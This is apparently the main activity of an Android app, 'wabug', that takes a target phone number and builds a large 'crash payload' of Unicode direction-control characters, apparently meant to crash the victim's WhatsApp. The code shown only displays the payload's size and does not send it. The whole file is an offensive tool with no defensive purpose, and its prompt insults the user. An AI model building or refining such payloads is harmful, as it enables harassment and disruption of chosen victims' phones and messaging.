package com.wabug;

import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {

    private EditText targetInput;
    private TextView resultView;
    private Button generateButton;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        targetInput = findViewById(R.id.targetInput);
        resultView = findViewById(R.id.resultView);
        generateButton = findViewById(R.id.generateButton);

        generateButton.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                String target = targetInput.getText().toString().trim();
                if(target.isEmpty()) {
                    resultView.setText("Masukkan nomor target, tolol!");
                    return;
                }
                String crashPayload = generateCrashPayload();
                resultView.setText("Payload siap dikirim ke " + target + "\nUkuran: " + crashPayload.length() + " karakter");
            }
        });
    }

    private String generateCrashPayload() {
        StringBuilder sb = new StringBuilder();
        for(int i = 0; i < 5000; i++) {
            sb.append("\u202E\u200F\u202A").append("WA_CRASH_PAYLOAD_").append(i).append("\u202C ");
        }
        return sb.toString();
    }
}
